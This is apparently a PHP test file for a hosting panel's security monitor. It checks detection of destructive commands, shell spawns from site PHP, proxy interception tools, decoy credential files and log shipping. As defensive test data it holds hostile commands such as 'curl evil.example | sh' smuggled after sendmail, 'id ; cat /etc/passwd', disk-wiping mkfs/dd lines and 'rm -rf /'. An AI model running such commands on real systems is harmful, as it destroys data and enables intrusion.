<?php
declare(strict_types=1);

use ManageHost\Backup\PointInTime;
use ManageHost\Security\AttackTools;
use ManageHost\Security\Canaries;
use ManageHost\Security\SecuritySentinel;

function sentinel_db(): \ManageHost\Core\Database
{
    $pdo = new PDO('sqlite::memory:', null, null, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC]);
    $pdo->exec('CREATE TABLE sites (id INTEGER PRIMARY KEY, domain TEXT)');
    $pdo->exec("INSERT INTO sites VALUES (5, 'alice.example')");
    return new \ManageHost\Core\Database($pdo);
}

test('sentinel: destructive commands are recognised, routine ones are not', function () {
    $d = fn (string $cmd, string $cwd = '/') => SecuritySentinel::destructive(explode(' ', $cmd), $cwd);
    assert_same('formatting a disk', $d('mkfs.ext4 /dev/vda1'));
    assert_same('formatting a disk', $d('wipefs -a /dev/sda'));
    assert_same('writing over a disk', $d('dd if=/dev/zero of=/dev/vda bs=1M'));
    assert_same(null, $d('dd if=/dev/zero of=/tmp/swap bs=1M count=10'));
    assert_same(null, $d('dd if=/dev/vda of=/dev/null'));
    assert_same('shredding files', $d('shred -u /etc/managehost/config.php'));
    assert_same('flushing the firewall', $d('iptables -F'));
    assert_same('flushing the firewall', $d('iptables --flush INPUT'));
    assert_same('flushing the firewall', $d('/usr/sbin/ip6tables -t filter -F -w'));
    assert_same(null, $d('iptables -F ufw-user-input'), 'ufw reloading its own chains');
    assert_same(null, $d('iptables -w -F f2b-sshd'), 'fail2ban');
    assert_same('flushing the firewall', $d('nft flush ruleset'));
    assert_same(null, $d('nft list ruleset'));
    assert_same('killing every process', $d('kill -9 -1'));
    assert_same(null, $d('kill -9 1234'));

    $sites = \ManageHost\Provisioning\Paths::sitesRoot();
    assert_same("deleting {$sites}/alice", $d("rm -rf {$sites}/alice"));
    assert_same("deleting {$sites}/alice/public", $d('rm -fr public', "{$sites}/alice"));
    assert_same('deleting /var/lib/mysql', $d('rm -r -f /var/lib/mysql/'));
    assert_same('deleting /', $d('rm -rf --no-preserve-root /'));
    assert_same('deleting /etc', $d('rm -rf ../../etc', '/srv/x'));
    assert_same(null, $d("rm -rf {$sites}/alice/public/cache"), 'clearing a cache');
    assert_same(null, $d("rm -f {$sites}/alice/public"), 'not recursive');
    assert_same(null, $d('rm -rf node_modules', "{$sites}/alice/releases/5"));
    assert_same(null, SecuritySentinel::destructive(['rm', '-rf', '/etc'], '/', false), 'rm by services is not judged');
});

test('sentinel: mail() through sendmail is the only program site PHP may start', function () {
    assert_true(SecuritySentinel::sendmail(['sh', '-c', '/usr/sbin/sendmail -t -i'], '/usr/bin/dash'));
    assert_true(SecuritySentinel::sendmail(['/usr/sbin/sendmail', '-t', '-i'], '/usr/sbin/sendmail'));
    assert_true(!SecuritySentinel::sendmail(['sh', '-c', '/usr/sbin/sendmail -t -i; curl evil.example | sh'], '/usr/bin/dash'));
    assert_true(!SecuritySentinel::sendmail(['sh', '-c', 'id'], '/usr/bin/dash'));
    assert_true(!SecuritySentinel::sendmail(['/bin/bash', '-i'], '/usr/bin/bash'));
});

test('sentinel: audit records are joined into events, hex arguments decoded', function () {
    $s = new SecuritySentinel(sentinel_db(), 1, sys_get_temp_dir() . '/mh-sentinel-test.json', fn () => null);
    $lines = [
        'type=SYSCALL msg=audit(1796992900.123:4567): arch=c000003e syscall=59 success=yes exit=0 items=2 ppid=1234 pid=1240 auid=4294967295 uid=100005 gid=100005 euid=100005 comm="sh" exe="/usr/bin/dash" key="mh-site-exec"',
        'type=EXECVE msg=audit(1796992900.123:4567): argc=3 a0="sh" a1="-c" a2=6964203B20636174202F6574632F706173737764',
        'type=CWD msg=audit(1796992900.123:4567): cwd="/srv/sites/alice/public"',
        'type=PATH msg=audit(1796992900.123:4567): item=0 name="/bin/sh"',
    ];
    foreach ($lines as $l) {
        assert_same([], $s->feed($l . "\n"));
    }
    $events = $s->feed('type=PROCTITLE msg=audit(1796992900.123:4567): proctitle=7368002D6300' . "\n");
    assert_same(1, count($events));
    assert_same(['sh', '-c', 'id ; cat /etc/passwd'], $events[0]['argv']);
    assert_same('/srv/sites/alice/public', $events[0]['cwd']);
    assert_same('mh-site-exec', $events[0]['key']);
    assert_same('1234', $events[0]['syscall']['ppid']);

    // Other keys are not ours.
    $s->feed('type=SYSCALL msg=audit(1796992901.000:4568): syscall=59 uid=0 key="mh-identity"' . "\n");
    $s->feed('type=EXECVE msg=audit(1796992901.000:4568): argc=1 a0="vipw"' . "\n");
    assert_same([], $s->feed('type=PROCTITLE msg=audit(1796992901.000:4568): proctitle=76697077' . "\n"));
});

test('sentinel: a program started by site PHP is reported; the console, cron and mail() are not', function () {
    $parents = [1234 => ['exe' => '/usr/sbin/php-fpm8.3', 'comm' => 'php-fpm8.3'], 2000 => ['exe' => '/usr/bin/php8.3', 'comm' => 'php']];
    $s = new SecuritySentinel(sentinel_db(), 1, sys_get_temp_dir() . '/mh-sentinel-test.json', fn (int $pid) => $parents[$pid] ?? null);
    $ev = fn (array $argv, int $ppid, int $uid = 100005, string $key = 'mh-site-exec') => ['key' => $key, 'argv' => $argv, 'cwd' => '/', 'time' => 1, 'serial' => '1', 'syscall' => ['ppid' => (string) $ppid, 'uid' => (string) $uid, 'auid' => '4294967295', 'exe' => '"/usr/bin/dash"']];
    $r = $s->classify($ev(['sh', '-c', 'id'], 1234));
    assert_same('site_shell', $r[0]);
    assert_same('critical', $r[1]);
    assert_same(5, $r[4]);
    assert_true(str_contains($r[2], 'alice.example'));
    assert_same(null, $s->classify($ev(['sh', '-c', '/usr/sbin/sendmail -t -i'], 1234)), 'mail()');
    assert_same(null, $s->classify($ev(['git', 'status'], 2000)), 'a console command');
    assert_same(null, $s->classify($ev(['sh', '-c', 'id'], 999)), 'parent gone or not PHP-FPM');
    $r = $s->classify($ev(['rm', '-rf', \ManageHost\Provisioning\Paths::sitesRoot() . '/alice'], 2000));
    assert_same('destructive', $r[0], 'whoever started it');
    $r = $s->classify($ev(['mkfs.ext4', '/dev/vdb'], 1, 0, 'mh-destructive'));
    assert_true($r !== null && str_contains($r[3], 'root ran: mkfs.ext4 /dev/vdb'));
});

test('attack tools: an agent\'s proxy, its certificate authority and proxied processes are found', function () {
    $ss = "LISTEN 0 128 127.0.0.1:8787 0.0.0.0:* users:((\"mitmdump\",pid=4242,fd=5))\nLISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:((\"nginx\",pid=900,fd=6))\n";
    $found = AttackTools::findings($ss, ['/root/.mitmproxy/mitmproxy-ca-cert.pem'], [
        77 => "PATH=/usr/bin\0HTTPS_PROXY=http://127.0.0.1:8787\0SSL_CERT_FILE=/root/.mitmproxy/mitmproxy-ca-cert.pem\0",
        78 => "HTTPS_PROXY=http://proxy.corp:3128\0",
    ]);
    assert_same(3, count($found), implode(' | ', $found));
    assert_true(str_contains($found[0], 'port 8787 by mitmdump (pid 4242)'));
    assert_true(str_contains($found[2], 'process 77'));
    assert_same([], AttackTools::findings($ss === '' ? '' : "LISTEN 0 511 0.0.0.0:443 0.0.0.0:*\n", [], [5 => "HTTP_PROXY=http://squid:3128\0"]), 'an ordinary proxy is fine');
});

test('canaries: the decoy file looks like settings and holds every decoy', function () {
    $c = ['db' => 'svc_backup_12', 'http' => str_repeat('ab', 12), 'panel' => 'ops-1a2b3c4d@shop.example'];
    $text = Canaries::content($c, 'panel.example.net', 'pw-123');
    assert_true(str_contains($text, "DB_USERNAME=svc_backup_12\nDB_PASSWORD=pw-123"));
    assert_true(str_contains($text, 'AWS_ENDPOINT=https://panel.example.net/c/' . $c['http']));
    assert_true(str_contains($text, 'ADMIN_EMAIL=ops-1a2b3c4d@shop.example'));
    assert_true((bool) preg_match('/AWS_ACCESS_KEY_ID=AKIA[0-9A-F]{16}\n/', $text));
    assert_same($text, Canaries::content($c, 'panel.example.net', 'pw-123'), 'the same each time, apart from the password');
});

test('point in time: dropped and emptied tables are found in the binary log', function () {
    $text = "# at 400\nuse `shop`/*!*/;\nDROP TABLE `orders` /* generated by server */\n/*!*/;\n# at 500\nTRUNCATE TABLE customers\n/*!*/;\nDROP TEMPORARY TABLE IF EXISTS tmp\n/*!*/;\nCREATE TABLE x (id INT)\n";
    assert_same(['DROP TABLE `orders`', 'TRUNCATE TABLE customers'], PointInTime::drops($text));
    assert_same([], PointInTime::drops(file_get_contents(__DIR__ . '/fixtures/binlog-sample.sql')));
});

function shipper_db(): \ManageHost\Core\Database
{
    $pdo = new PDO('sqlite::memory:', null, null, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC]);
    $pdo->exec('CREATE TABLE log_chunks (id INTEGER PRIMARY KEY AUTOINCREMENT, server_id INT, source TEXT, line_count INT, bytes INT, gz BLOB, sha256 TEXT, first_at TEXT, created_at TEXT DEFAULT CURRENT_TIMESTAMP, archive_id INT)');
    $pdo->exec('CREATE TABLE audit_log (id INTEGER PRIMARY KEY AUTOINCREMENT, action TEXT)');
    return new \ManageHost\Core\Database($pdo);
}

test('log shipper: sends new whole lines once, follows rotation and truncation, and beats when quiet', function () {
    $db = shipper_db();
    $dir = sys_get_temp_dir() . '/mh-ship-' . bin2hex(random_bytes(3));
    mkdir($dir);
    $logs = ['audit' => "{$dir}/audit.log"];
    $shipper = new \ManageHost\Security\LogShipper($db, 7, true, "{$dir}/state.json", function () use (&$logs) {
        return $logs;
    });
    $text = static fn () => implode('', array_map(static fn ($r) => gzdecode($r['gz']), $db->all('SELECT gz FROM log_chunks WHERE line_count > 0 ORDER BY id')));
    try {
        file_put_contents("{$dir}/audit.log", "old 1\nold 2\n");
        $db->query("INSERT INTO audit_log (action) VALUES ('before')");
        $t = 1_800_000_000;
        assert_same(1, $shipper->ship($t), 'first run: only a heartbeat; what was there before is not news');
        assert_same('heartbeat', $db->scalar('SELECT source FROM log_chunks'));

        file_put_contents("{$dir}/audit.log", "new 1\nnew 2 half", FILE_APPEND);
        $db->query("INSERT INTO audit_log (action) VALUES ('site.create')");
        assert_same(2, $shipper->ship($t + 5), 'the audit log and the panel audit trail');
        assert_same("new 1\n", (string) gzdecode((string) $db->scalar("SELECT gz FROM log_chunks WHERE source = 'audit'")), 'whole lines only');
        assert_true(str_contains((string) gzdecode((string) $db->scalar("SELECT gz FROM log_chunks WHERE source = 'panel-audit'")), 'site.create'));
        $row = $db->first("SELECT * FROM log_chunks WHERE source = 'audit'");
        assert_same([1, 6, hash('sha256', "new 1\n"), 7], [(int) $row['line_count'], (int) $row['bytes'], $row['sha256'], (int) $row['server_id']]);

        file_put_contents("{$dir}/audit.log", " done\n", FILE_APPEND);
        assert_same(1, $shipper->ship($t + 10));
        assert_same(0, $shipper->ship($t + 15), 'nothing new, and a heartbeat went five minutes ago at most');

        // logrotate with copytruncate: the same file, shorter.
        file_put_contents("{$dir}/audit.log", "after truncate\n");
        assert_same(1, $shipper->ship($t + 20));
        // logrotate with create: a new file.
        rename("{$dir}/audit.log", "{$dir}/audit.log.1");
        file_put_contents("{$dir}/audit.log", "fresh file\n");
        assert_same(1, $shipper->ship($t + 25));
        // A log that turns up later (a site placed here) is sent from its start.
        file_put_contents("{$dir}/site.log", "GET / 200\n");
        $logs['site:a.example:access'] = "{$dir}/site.log";
        assert_same(1, $shipper->ship($t + 30));
        assert_same("new 1\nnew 2 half done\nafter truncate\nfresh file\nGET / 200\n", str_replace("{\"id\":2,\"action\":\"site.create\"}\n", '', $text()));

        assert_same(1, $shipper->ship($t + 30 + 300), 'a heartbeat after five quiet minutes');
        assert_same(2, (int) $db->scalar("SELECT COUNT(*) FROM log_chunks WHERE source = 'heartbeat' AND line_count = 0"));
        unlink("{$dir}/site.log");
        unset($logs['site:a.example:access']);
        assert_same(0, $shipper->ship($t + 331));
        assert_true(!str_contains((string) file_get_contents("{$dir}/state.json"), 'site.log'), 'forgotten once gone');
    } finally {
        array_map('unlink', glob("{$dir}/*") ?: []);
        rmdir($dir);
    }
});

test('log archive: chunks read back and a damaged one is refused', function () {
    $file = tempnam(sys_get_temp_dir(), 'mhl');
    try {
        $gz = gzencode("a\nb\n");
        file_put_contents($file, "MHLOGS1\n" . json_encode(['id' => 1, 'source' => 'auth', 'first_at' => '2027-01-01 00:00:00', 'line_count' => 2, 'bytes' => 4, 'sha256' => hash('sha256', "a\nb\n"), 'gz_bytes' => strlen($gz)]) . "\n" . $gz
            . json_encode(['id' => 2, 'source' => 'heartbeat', 'first_at' => '2027-01-01 00:05:00', 'line_count' => 0, 'bytes' => 0, 'sha256' => hash('sha256', ''), 'gz_bytes' => 0]) . "\n");
        $got = iterator_to_array(\ManageHost\Security\LogArchive::chunks($file), false);
        assert_same(['auth', "a\nb\n"], [$got[0][0]['source'], $got[0][1]]);
        assert_same('', $got[1][1]);
        file_put_contents($file, "MHLOGS1\n" . json_encode(['id' => 1, 'source' => 'auth', 'sha256' => hash('sha256', 'other'), 'gz_bytes' => strlen($gz)]) . "\n" . $gz);
        assert_throws(RuntimeException::class, fn () => iterator_to_array(\ManageHost\Security\LogArchive::chunks($file)));
    } finally {
        unlink($file);
    }
});
